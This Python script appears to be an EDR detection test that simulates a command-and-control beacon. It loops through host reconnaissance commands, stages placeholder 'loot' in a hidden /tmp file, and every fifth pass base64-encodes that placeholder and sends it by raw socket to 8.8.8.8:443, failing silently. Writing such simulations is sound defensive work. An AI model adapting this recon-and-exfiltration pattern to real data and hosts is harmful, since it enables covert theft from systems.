import os
import time
import subprocess
import signal
import sys
import base64
import socket

def edr_intervention(signum, frame):
    print("\n[FATAL ERROR] C2 CONNECTION TO COMMAND SERVER SEVERED!")
    print("[!] CHRONO-SENTINEL EDR INTERVENTION DETECTED.")
    print("[!] DATA EXFILTRATION HALTED.")
    sys.exit(1)

signal.signal(signal.SIGTERM, edr_intervention)

print("\n[!] =========================================")
print("[!] THREAT CLASS: C2 BEACON & EXFILTRATION")
print("[!] PROFILE: ADVANCED PERSISTENT THREAT (APT)")
print("[!] =========================================\n")

def simulate_exfil(data):
    try:
        # Mimics encrypting/encoding stolen data before sending
        encoded = base64.b64encode(data.encode())
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1)
        # Generates the 'connect' syscall signature without needing a real malicious server
        s.connect(("8.8.8.8", 443)) 
        s.sendall(encoded)
        s.close()
    except:
        pass # Real malware fails silently if the network drops

def safe_recon(command_list):
    """Executes recon commands safely. If a binary is missing, it won't crash."""
    try:
        subprocess.run(command_list, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except FileNotFoundError:
        pass

try:
    print("[*] Injecting into memory... Beginning aggressive network recon.")
    counter = 0
    while True:
        # 1. Realistic Reconnaissance (execve syscalls)
        # Using modern, guaranteed Linux binaries instead of outdated ones
        safe_recon(["whoami"])
        safe_recon(["id"])
        safe_recon(["uname", "-a"])
        safe_recon(["ss", "-tuln"]) # The modern replacement for netstat
        safe_recon(["ps", "aux"])
        
        # 2. Data Staging (openat syscalls)
        exfil_file = "/tmp/.staged_loot.b64"
        with open(exfil_file, "a") as f:
            f.write("simulated_stolen_system_hash\n")
            
        # 3. Hiding the Loot (fchmodat syscalls - The Tripwire for your EDR)
        os.chmod(exfil_file, 0o600) 
        
        # 4. Exfiltration (Network syscalls)
        if counter % 5 == 0:
            simulate_exfil("simulated_stolen_system_hash")
            
        counter += 1
        time.sleep(0.1)

except KeyboardInterrupt:
    print("\n[-] C2 Beacon stopped.")
